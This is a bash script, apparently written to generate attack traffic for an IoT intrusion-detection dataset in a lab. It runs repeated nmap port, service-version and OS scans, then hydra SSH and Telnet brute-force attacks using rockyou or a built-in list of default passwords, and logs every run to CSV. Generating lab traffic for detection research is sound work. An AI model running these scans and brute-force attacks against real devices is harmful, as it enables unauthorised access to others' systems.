#!/bin/bash

# ═════════════════════════════════════════════
# VM1 Attack Suite - FINAL VERSION (10x Repeats)
# ═════════════════════════════════════════════

TARGET="192.168.1.215"
VM_IP=$(hostname -I | awk '{print $1}')
LOG_DIR="$HOME/iot_attacks/logs"
ATTACK_LOG="$LOG_DIR/attack_log.csv"

mkdir -p "$LOG_DIR"

# Create attack log header if doesn't exist
if [ ! -f "$ATTACK_LOG" ]; then
    echo "timestamp,attack_type,target,port,duration,status,vm" > "$ATTACK_LOG"
fi

echo "========================================="
echo "VM1 Attack Suite - FINAL (10x Repeats)"
echo "========================================="
echo "VM IP: $VM_IP"
echo "Target: $TARGET"
echo "Start time: $(date)"
echo ""
echo "Attack Schedule:"
echo "  1. Fast Port Scans 10x (~2.5h) + 5min break"
echo "  2. Service Version Detection 10x (~30min) + 5min break"
echo "  3. OS Fingerprinting 10x (~20min) + 5min break"
echo "  4. SSH Brute Port 2244 (2h) + 5min break"
echo "  5. Telnet Brute Port 23 (2h)"
echo "Total duration: ~7.5 hours"
echo "Expected flows: ~1,260"
echo "========================================="
echo ""

# ═════════════════════════════════════════════
# ATTACK 1: Fast Port Scans (10x)
# ═════════════════════════════════════════════
echo ""
echo "========================================="
echo "[$(date)] Attack 1/5: Fast Port Scans (10x)"
echo "========================================="
echo "Strategy: Repeated fast scans to create port sequence pattern"
echo "Expected: 80 flows (8 ports × 10 scans)"
echo "Duration: ~2.5 hours"
echo "========================================="

SCAN_COUNT=10
SCAN_DELAY=60  # 1 minute between scans

ATTACK_START=$(date +%s)

for i in $(seq 1 $SCAN_COUNT); do
    echo ""
    echo "[$(date)] Fast Scan $i/$SCAN_COUNT starting..."
    
    SCAN_START=$(date +%s)
    
    # Fast aggressive full port scan
    nmap -sS -p- -T4 --max-retries 1 --host-timeout 15m $TARGET \
        > "$LOG_DIR/fast_scan_${i}.log" 2>&1
    
    SCAN_END=$(date +%s)
    SCAN_DURATION=$((SCAN_END - SCAN_START))
    
    echo "  ✓ Fast Scan $i complete: ${SCAN_DURATION}s"
    echo "$(date +"%Y-%m-%d %H:%M:%S"),port_scan_fast,${TARGET},all,${SCAN_DURATION},completed,vm1" >> "$ATTACK_LOG"
    
    # Wait between scans (except after last one)
    if [ $i -lt $SCAN_COUNT ]; then
        echo "  Waiting ${SCAN_DELAY}s before next scan..."
        sleep $SCAN_DELAY
    fi
done

ATTACK_END=$(date +%s)
ATTACK_DURATION=$((ATTACK_END - ATTACK_START))

echo ""
echo "✓ Attack 1 Complete: $((ATTACK_DURATION / 60)) minutes"
echo "$(date +"%Y-%m-%d %H:%M:%S"),port_scan_fast_suite,${TARGET},all,${ATTACK_DURATION},completed,vm1" >> "$ATTACK_LOG"

echo ""
echo "[$(date)] Recovery break (5 min)..."
sleep 300

# ═════════════════════════════════════════════
# ATTACK 2: Service Version Detection (10x)
# ═════════════════════════════════════════════
echo ""
echo "========================================="
echo "[$(date)] Attack 2/5: Service Version Detection (10x)"
echo "========================================="
echo "Strategy: Repeated version probes for service fingerprinting"
echo "Expected: 80 flows (8 ports × 10 scans)"
echo "Duration: ~30 minutes"
echo "========================================="

ATTACK_START=$(date +%s)

for i in $(seq 1 $SCAN_COUNT); do
    echo ""
    echo "[$(date)] Version Scan $i/$SCAN_COUNT starting..."
    
    SCAN_START=$(date +%s)
    
    # Service version detection on known ports
    nmap -sV -p 22,23,80,443,2244,3000,5000,8080,8086 $TARGET \
        > "$LOG_DIR/version_scan_${i}.log" 2>&1
    
    SCAN_END=$(date +%s)
    SCAN_DURATION=$((SCAN_END - SCAN_START))
    
    echo "  ✓ Version Scan $i complete: ${SCAN_DURATION}s"
    echo "$(date +"%Y-%m-%d %H:%M:%S"),service_version_detect,${TARGET},multiple,${SCAN_DURATION},completed,vm1" >> "$ATTACK_LOG"
    
    # Wait between scans (except after last one)
    if [ $i -lt $SCAN_COUNT ]; then
        echo "  Waiting ${SCAN_DELAY}s before next scan..."
        sleep $SCAN_DELAY
    fi
done

ATTACK_END=$(date +%s)
ATTACK_DURATION=$((ATTACK_END - ATTACK_START))

echo ""
echo "✓ Attack 2 Complete: $((ATTACK_DURATION / 60)) minutes"
echo "$(date +"%Y-%m-%d %H:%M:%S"),version_detect_suite,${TARGET},multiple,${ATTACK_DURATION},completed,vm1" >> "$ATTACK_LOG"

echo ""
echo "[$(date)] Recovery break (5 min)..."
sleep 300

# ═════════════════════════════════════════════
# ATTACK 3: OS Fingerprinting (10x)
# ═════════════════════════════════════════════
echo ""
echo "========================================="
echo "[$(date)] Attack 3/5: OS Fingerprinting (10x)"
echo "========================================="
echo "Strategy: Repeated OS detection for TCP stack fingerprinting"
echo "Expected: 80 flows (8 ports × 10 scans)"
echo "Duration: ~20 minutes"
echo "========================================="

ATTACK_START=$(date +%s)

for i in $(seq 1 $SCAN_COUNT); do
    echo ""
    echo "[$(date)] OS Scan $i/$SCAN_COUNT starting..."
    
    SCAN_START=$(date +%s)
    
    # OS fingerprinting (requires sudo)
    sudo nmap -O -p 22,23,80,443,2244,3000,5000,8080,8086 $TARGET \
        > "$LOG_DIR/os_scan_${i}.log" 2>&1
    
    SCAN_END=$(date +%s)
    SCAN_DURATION=$((SCAN_END - SCAN_START))
    
    echo "  ✓ OS Scan $i complete: ${SCAN_DURATION}s"
    echo "$(date +"%Y-%m-%d %H:%M:%S"),os_fingerprint,${TARGET},multiple,${SCAN_DURATION},completed,vm1" >> "$ATTACK_LOG"
    
    # Wait between scans (except after last one)
    if [ $i -lt $SCAN_COUNT ]; then
        echo "  Waiting ${SCAN_DELAY}s before next scan..."
        sleep $SCAN_DELAY
    fi
done

ATTACK_END=$(date +%s)
ATTACK_DURATION=$((ATTACK_END - ATTACK_START))

echo ""
echo "✓ Attack 3 Complete: $((ATTACK_DURATION / 60)) minutes"
echo "$(date +"%Y-%m-%d %H:%M:%S"),os_fingerprint_suite,${TARGET},multiple,${ATTACK_DURATION},completed,vm1" >> "$ATTACK_LOG"

echo ""
echo "[$(date)] Recovery break (5 min)..."
sleep 300

# ═════════════════════════════════════════════
# ATTACK 4: SSH Brute Force (Port 2244)
# ═════════════════════════════════════════════
echo ""
echo "========════================================"
echo "[$(date)] Attack 4/5: SSH Brute Force (Port 2244)"
echo "========================================="
echo "Target: ${TARGET}:2244"
echo "Wordlist: rockyou.txt (top 10,000 passwords)"
echo "Duration: 2 hours (timeout)"
echo "Expected: ~500 flows"
echo "========================================="

ATTACK_START=$(date +%s)

# Check if hydra is installed
if ! command -v hydra &> /dev/null; then
    echo "  ⚠ Hydra not installed, installing..."
    sudo apt-get update -qq
    sudo apt-get install -y hydra > /dev/null 2>&1
fi

# Prepare password list (top 10,000 from rockyou)
WORDLIST="/usr/share/wordlists/rockyou.txt"
SHORT_LIST="$LOG_DIR/rockyou_10k.txt"

if [ ! -f "$WORDLIST" ] && [ ! -f "$WORDLIST.gz" ]; then
    echo "  ⚠ rockyou.txt not found, using fallback wordlist"
    # Create simple fallback
    cat > "$SHORT_LIST" << 'PASSLIST'
admin
password
123456
12345678
raspberry
pi
root
admin123
password123
welcome
letmein
qwerty
monkey
dragon
master
PASSLIST
else
    # Extract top 10,000 passwords
    if [ ! -f "$SHORT_LIST" ]; then
        echo "  Preparing wordlist (top 10,000)..."
        if [ -f "$WORDLIST.gz" ]; then
            gunzip -c "$WORDLIST.gz" | head -10000 > "$SHORT_LIST"
        else
            head -10000 "$WORDLIST" > "$SHORT_LIST"
        fi
    fi
fi

# Run SSH brute force with 2-hour timeout
echo "  Starting SSH brute force attack..."
echo "  [This will run for 2 hours or until wordlist exhausted]"

timeout 7200 hydra -l admin -P "$SHORT_LIST" \
    -t 4 -w 10 -f \
    ssh://${TARGET}:2244 \
    > "$LOG_DIR/ssh_brute.log" 2>&1

ATTACK_END=$(date +%s)
ATTACK_DURATION=$((ATTACK_END - ATTACK_START))

echo ""
echo "✓ Attack 4 Complete: $((ATTACK_DURATION / 60)) minutes"
echo "$(date +"%Y-%m-%d %H:%M:%S"),ssh_brute_force,${TARGET},2244,${ATTACK_DURATION},completed,vm1" >> "$ATTACK_LOG"

echo ""
echo "[$(date)] Recovery break (5 min)..."
sleep 300

# ═════════════════════════════════════════════
# ATTACK 5: Telnet Brute Force (Port 23)
# ═════════════════════════════════════════════
echo ""
echo "========================================="
echo "[$(date)] Attack 5/5: Telnet Brute Force (Port 23)"
echo "========================================="
echo "Target: ${TARGET}:23"
echo "Wordlist: rockyou.txt (top 10,000 passwords)"
echo "Duration: 2 hours (timeout)"
echo "Expected: ~500 flows"
echo "========================================="

ATTACK_START=$(date +%s)

# Run Telnet brute force with 2-hour timeout
echo "  Starting Telnet brute force attack..."
echo "  [This will run for 2 hours or until wordlist exhausted]"

timeout 7200 hydra -l admin -P "$SHORT_LIST" \
    -t 4 -w 10 -f \
    telnet://${TARGET}:23 \
    > "$LOG_DIR/telnet_brute.log" 2>&1

ATTACK_END=$(date +%s)
ATTACK_DURATION=$((ATTACK_END - ATTACK_START))

echo ""
echo "✓ Attack 5 Complete: $((ATTACK_DURATION / 60)) minutes"
echo "$(date +"%Y-%m-%d %H:%M:%S"),telnet_brute_force,${TARGET},23,${ATTACK_DURATION},completed,vm1" >> "$ATTACK_LOG"

# ═════════════════════════════════════════════
# COMPLETION SUMMARY
# ═════════════════════════════════════════════
echo ""
echo "========================================="
echo "VM1 ATTACK SUITE COMPLETE!"
echo "========================================="
echo "End time: $(date)"
echo "VM: $VM_IP"
echo "Target: $TARGET"
echo ""
echo "Attack Summary:"
echo "  1. Fast Port Scans (10x): COMPLETE"
echo "  2. Service Version Detection (10x): COMPLETE"
echo "  3. OS Fingerprinting (10x): COMPLETE"
echo "  4. SSH Brute Force: COMPLETE"
echo "  5. Telnet Brute Force: COMPLETE"
echo ""
echo "Expected total flows: ~1,260"
echo "  - Fast scans: ~80 flows (8 ports × 10 scans)"
echo "  - Version detect: ~80 flows (8 ports × 10 scans)"
echo "  - OS fingerprint: ~80 flows (8 ports × 10 scans)"
echo "  - SSH brute: ~500 flows"
echo "  - Telnet brute: ~500 flows"
echo ""
echo "Check results on RPi:"
echo "  tail -100 ~/iot_project/features/device_150_*.csv"
echo "  wc -l ~/iot_project/features/device_150_*.csv"
echo ""
echo "Attack log: $ATTACK_LOG"
echo "========================================="

# Final log entry
echo "$(date +"%Y-%m-%d %H:%M:%S"),vm1_attack_suite_complete,${TARGET},all,0,completed,vm1" >> "$ATTACK_LOG"

echo ""
echo "All attacks completed successfully!"
